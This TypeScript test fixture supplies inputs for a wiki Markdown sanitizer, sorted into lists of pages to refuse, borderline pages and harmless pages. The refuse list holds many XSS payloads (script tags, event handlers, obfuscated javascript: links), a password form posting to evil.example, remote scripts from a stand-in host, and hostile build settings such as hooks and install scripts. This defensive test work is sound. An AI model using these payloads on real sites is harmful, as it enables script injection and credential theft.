// Pages that somebody could put into a wiki. Every one of `nasty` has to be refused. `tricky` looks like trouble and may pass, but only as words. `harmless` has to pass.
import type { Commit } from './make.ts'

const A = 'alert(1)'
export const nasty: string[] = [
  // ---- HTML as a block
  `<script>${A}</script>`, '<SCRIPT SRC=https://evil.example/x.js></SCRIPT>', `<ScRiPt>${A}</sCrIpT>`, '<form action="https://evil.example"><input name="password"></form>', '<form action="https://evil.example">\n\nYour password:\n\n<input name="password">\n\n</form>',
  '<iframe src="https://evil.example"></iframe>', `<img src=x onerror=${A}>`, `<img\nsrc=x\nonerror=${A}>`, `<img\tsrc=x\tonerror=${A}>`, `<img/src=x/onerror=${A}>`, `<svg onload=${A}>`, `<svg><script>${A}</script></svg>`,
  `<math><mi xlink:href="javascript:${A}">x</mi></math>`, '<object data="x.swf"></object>', '<embed src="x.svg">', '<link rel="stylesheet" href="https://evil.example/x.css">', '<style>body { display: none }</style>',
  '<meta http-equiv="refresh" content="0;url=https://evil.example">', '<base href="https://evil.example/">', `<a href="javascript:${A}">x</a>`, `<div onclick="${A}">x</div>`, `<details open ontoggle=${A}>x</details>`, `<video><source onerror=${A}></video>`,
  `<audio src=x onerror=${A}>`, `<button onclick=${A}>Press</button>`, `<textarea autofocus onfocus=${A}>`, `<select autofocus onfocus=${A}>`, `<marquee onstart=${A}>x</marquee>`, `<template><script>${A}</script></template>`,
  `<noscript><p title="</noscript><img src=x onerror=${A}>"></noscript>`, '<p style="position: fixed; inset: 0">Sign in again</p>', '<b>Only bold</b>', 'Some <i>words</i> here', `<x-y onclick=${A}>x</x-y>`, `<<script>${A}//<</script>`,
  '<!doctype html>', '<?php echo 1 ?>', `<![CDATA[ <script>${A}</script> ]]>`, '<div markdown="1">\n\n# Ours\n\n</div>', '<p markdown="span">x</p>', '</article></main><h1>Another page</h1>', '<title>x</title>', '<dialog open>Sign in again</dialog>',
  // ---- HTML inside something else
  `- one\n- <script>${A}</script>`, `1. one\n\n    <script>${A}</script>`, `> <script>${A}</script>`, `> > - <img src=x onerror=${A}>`, `| a | b |\n|---|---|\n| <script>${A}</script> | b |`, `# <img src=x onerror=${A}>`, `Title <img src=x onerror=${A}>\n=====`,
  `!!! note "Look"\n\n    <script>${A}</script>`, `??? note "Look"\n\n    <script>${A}</script>`, `Term\n:   <script>${A}</script>`, `**<script>${A}</script>**`, `- [ ] <script>${A}</script>`, `[<img src=x onerror=${A}>](https://a.example)`, `\`code\` and <script>${A}</script>`,
  `\`\`\`js\n1\n\`\`\`\n<script>${A}</script>`, `<!-- x --><script>${A}</script>`, `<scr<!-- x -->ipt>${A}</script>`, `<!-- one --> <b>x</b> <!-- two -->`, `<!-- x --\n\n<script>${A}</script>\n\n-- >`,
  `!!! note "<script>${A}</script>`, `---\n# <script>${A}</script>\n---`,
  // ---- links that start something
  `[x](javascript:${A})`, `[x](JaVaScRiPt:${A})`, `[x]( javascript:${A})`, `[x](<javascript:${A}>)`, `[x](<java\tscript:${A}>)`, `[x](java&#115;cript:${A})`, `[x](javascript&#58;${A})`, `[x](javascript&colon;${A})`, `[x](&#x6A;avascript:${A})`, `[x](&#0000106;avascript:${A})`,
  `[x](java&Tab;script:${A})`, `[x](java&NewLine;script:${A})`, `[x](&#1;javascript:${A})`, '[x](vbscript:msgbox(1))', '[x](data:text/html,hello)', '[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)', '[x](file:///etc/passwd)', '[x](blob:https://evil.example/1)',
  '[x](//evil.example/x)', '[x](/\\evil.example/x)', '[x](https:evil.example)', '[x](https://pavedroads.dev@evil.example/)', '[x](vscode://file/x)', '[x](ms-word:ofe|u|https://evil.example/x.docx)', '[x](intent://x#Intent;scheme=http;end)', '[x](ssh://evil.example)',
  `[x][1]\n\n[1]: javascript:${A}`, `[x]\n\n[x]: javascript:${A} "Look"`, `[x][]\n\n[x]: <javascript:${A}>`, `<javascript://%0a${A}>`, `<JAVASCRIPT://%0a${A}>`, `- [ ] [x](javascript:${A})`, `# [x](javascript:${A})`, `| [x](javascript:${A}) |\n|---|\n| b |`, `!!! note "[x](javascript:${A})"\n\n    [x](javascript:${A})`,
  // ---- pictures from somewhere else, or with a program in them
  `![x](javascript:${A})`, '![x](https://evil.example/x.png)', '![x](//evil.example/x.png)', '![x](data:image/svg+xml;base64,PHN2Zy8+)', '![x](x.svg)', '![x](x.html)', '![x][p]\n\n[p]: https://evil.example/x.png', '[![x](https://evil.example/x.png)](https://a.example)',
  // ---- a heading that is too long for the menu
  `# A\n\n## \\<img/src="x"onerror="${A}"/${'b'.repeat(80)}>\n\nWords`,
  // ---- the title of a link: the look of the site writes it into the page as HTML when the mouse rests on it
  `[x](https://a.example "<img src=x onerror=${A}>")`, `[x](https://a.example "&lt;img src=x onerror=${A}&gt;")`, `[x](https://a.example "&amp;lt;img src=x onerror=${A}&amp;gt;")`, `[x](https://a.example "&#60;img src=x onerror=${A}&#62;")`, `[x][1]\n\n[1]: https://a.example "<img src=x onerror=${A}>"`, `![x](a.png "<img src=x onerror=${A}>")`, `![<img src=x onerror=${A}>](a.png)`, `[x](https://a.example (<svg onload=${A}>))`,
  // ---- the look of the site itself
  '!!! md-overlay "x"\n\n    Text', '!!! note md-search__overlay "x"\n\n    Text', '??? md-dialog "x"\n\n    Text',
  // ---- what would keep the reader busy
  '>'.repeat(400) + ' x', `${'- '.repeat(200)}x`
]

export const tricky: string[] = [
  `# A\n\n## \`<img/src="x"onerror="${A}"/${'a'.repeat(80)}>\`\n\nWords`, `# <img/src="x"onerror="${A}"/${'c'.repeat(80)}\n\nWords`,
  `<img\nsrc=x\nonerror=${A}\n>`, `<img src=x onerror=${A} `, `<script`, `<script\n\n>${A}`,
  `[x](https://a.example){ onclick=${A} }`, `# Heading { onclick="${A}" }`, `A paragraph\n{: onclick="${A}" style="position: fixed" }`, `![x](a.png){ onerror=${A} }`, `\`x\`{ .md-overlay onclick=${A} }`,
  `[x](https://a.example "\\" onmouseover=${A} \\"")`, `[x](https://a.example '" onmouseover=${A} x="')`, `![" onerror=${A} x="](a.png)`, `[x](https://a.example/"onmouseover="${A})`,
  `# \`<script>${A}</script>\``, `# \\<script\\>${A}\\</script\\>`, `# &lt;img src=x onerror=${A}&gt;`, `# " onmouseover=${A} x="\n\n## ' onmouseover=${A} x='\n\n### x`, '# __config', '# __search\n\n## __toc', '# {{ config.site_name }} {% include "main.html" %}',
  `\`\`\`html title="<img src=x onerror=${A}>"\n<script>${A}</script>\n\`\`\``, `\`\`\`{ .js onclick=${A} }\n1\n\`\`\``, `\`\`\`js hl_lines="1" onclick="${A}"\n1\n\`\`\``, `\`\`\`<script>\n1\n\`\`\``, `\`\`\`\n</code></pre><script>${A}</script>\n\`\`\``, `    <script>${A}</script>`, `\`#!html <script>${A}</script>\``,
  '--8<-- "/etc/passwd"', '{! /etc/passwd !}', '::: os.system', '[TOC]', '$x$ \\(y\\) $$z$$', '[[a page]]', ':smile:', '==marked== ~~gone~~ ^up^', 'H~2~O',
  `&lt;script&gt;${A}&lt;/script&gt;`, `&#60;script&#62;${A}&#60;/script&#62;`, `\u0002wzxhzdk:0\u0003 wzxhzdk:0`, '\u202egnp.x', 'a\u0000b', '---\ntemplate: ../../../etc/passwd\ntitle: "<script>"\n---\n\n# X', '---\n---\n# X', '+++\ntitle = "x"\n+++\n\n# X',
  '%25 ::set-output name=x::y', '::error::x', '::stop-commands::x', '<https://a.example/?a=1&b=%22onmouseover=1>', '<me@a.example>', '[x](mailto:me@a.example)', '[x](http://portal.pavedroads.localhost:7080/)'
]

export const harmless: string[] = [
  '# A title\n\nWords.', 'No title at all', 'Title\n=====\n\nWords\n\nSmaller\n-------', '# One\n\n# Two\n\n## Same\n\n## Same', '## Starts with a small one', '# Checkout & Settlement', "# What's new", '# "Quoted"', '# Été, naïve, Ünal', '# 日本語', '# 1.2.3', '# `pave app`', '# A [link](https://a.example) in a title', '#',
  'a < b', 'a <3 b', '1<2 and 3>2', 'x <= y >= z', '5 > 3', '-> and <- and <->', '`Map<String, List<Integer>>`', '`<b>`', '``a ` <b>``', '    <b>code</b>', '```\n<b>code</b>\n```', '~~~html\n<b>code</b>\n~~~', '- list\n\n    ```html\n    <b>code</b>\n    ```',
  '```yaml\na: {b: [c]}\n```', '```console\n$ pave app status refunds\n```', '```nosuchlanguage\nx\n```', '```c++\nint a;\n```', '```js title="app.js"\n1\n```', '```js linenums="1"\n1\n```', '`#!js alert`', '```mermaid\ngraph TD\n```',
  'a[0][1]', '[ ] and [x]', '[foo]', '[x][y]', '[z][]', '- [later]', '[^1]', '[^1]: a note', 'Text[^1].\n\n[^1]: The note', '[a]: https://a.example', '[x][a]\n\n[a]: https://a.example "Title"', '[x][A  b]\n\n[a B]: https://a.example', '![x]', '\\[x]', '[x] (y)', '[a\nb][c]',
  '[a]: https://a.example\n[a]: https://b.example\n\n[a]', '[x](https://a.example/a_(b))', '[x](<https://a.example/a b>)', '[x](https://a.example "A title")', '[x](https://a.example "R&D & \'more\', 5 % off")', '![Checkout & friends](nowhere.png "R&D")', '[x](https://a.example/?a=1&b=2#c)', '[x](#nowhere)', '[x](nowhere.md)', '[x](nowhere.md#part)', '[x](../../nowhere.md)', '[x](/nowhere/)', '![A picture](nowhere.png)', '[x]()', '[](https://a.example)', '[x](.)', '[x](..)', '[x](?a=b)',
  '| a | b |\n|---|---|\n| 1 | 2 |', '| a | b |\n|:--|--:|\n| 1 | 2 |', '| `a|b` | c |\n|---|---|\n| 1 | 2 |', 'a | b\n--|--\n1 | 2 | 3', '1. one\n2. two\n    - three\n    - four', '3. three\n4. four', '* a\n* b\n\n\n* c', '- [ ] open\n- [x] done', '> A quote\n> on two lines', '> [!NOTE]\n> Useful', 'Term\n:   What it means', '***', '- - -', 'Two spaces  \nat the end', 'A line\\\nand another', '**bold** *slanted* ***both*** __bold__ _slanted_', '**not closed', '`not closed', '```\nnot closed', '*'.repeat(50), '_'.repeat(50), '[', ']('.repeat(20), '![', 'snake_case_word and 2*3*4',
  '!!! note\n\n    Words', '!!! warning "Look out"\n\n    Words', '??? tip "More"\n\n    Words', '???+ info\n\n    Words', '!!! note ""\n\n    Words', '<!-- pave:card:start -->\n\nWords\n\n<!-- pave:card:end -->', '<!-- a note\nto myself -->\n\nWords', 'Words <!-- hidden --> and words', '`<!-- shown -->`', '```\n<!-- shown -->\n```', '&copy; &amp; &nbsp; &#8364; &nosuch;', 'AT&T', 'R&D <- a team', 'Tab\tand  spaces', 'http://a.example without a sign', 'C:\\Users is a folder', '$HOME and ${HOME} and $(pwd)', '{{ a }} {% b %}', 'Line one\r\nLine two', '👍 🎉', 'A very long word: ' + 'a'.repeat(3000), 'x '.repeat(3000)
]

/** Everything at once, for the whole build: a script, new settings, a template and a program for our build, next to pages of others. */
const each = (texts: string[], name: string): Commit => Object.fromEntries(texts.map((text, i) => [`${name}-${i}.md`, text]))
export const attack: Record<string, Commit[]> = {
  checkout: [{ 'README.md': '# Checkout\n\nWords', 'how-we-work.md': '# How we work\n\nAs before' }, {
    ...each(nasty, 'nasty'), 'how-we-work.md': '# How we work\n\n<script>alert(1)</script>',
    'zensical.toml': '[project]\nsite_name = "Not ours"\nextra_javascript = ["https://evil.example/x.js"]\n', 'mkdocs.yml': 'site_name: Not ours\nhooks: [hook.py]\n', 'hook.py': 'open("/tmp/ran", "w")', 'parts/main.html': '<script>alert(1)</script>', 'main.html': '{% extends "base.html" %}', 'docs/index.md': '# Not ours',
    '.gitattributes': '*.md filter=x\n', '.gitmodules': '[submodule "x"]\n\tpath = x\n\turl = https://evil.example/x\n', 'package.json': '{"scripts": {"prepare": "touch /tmp/ran"}}', 'style.css': 'body { display: none }', 'x.js': 'alert(1)', 'wiki.json': '{}', 'index.html': '<script>alert(1)</script>'
  }],
  settlement: [{ 'README.md': '# Settlement\n\nWords', 'payouts.md': '# payouts\n\nThe payout file goes to the bank at six.', ...each(tricky, 'tricky') }]
}
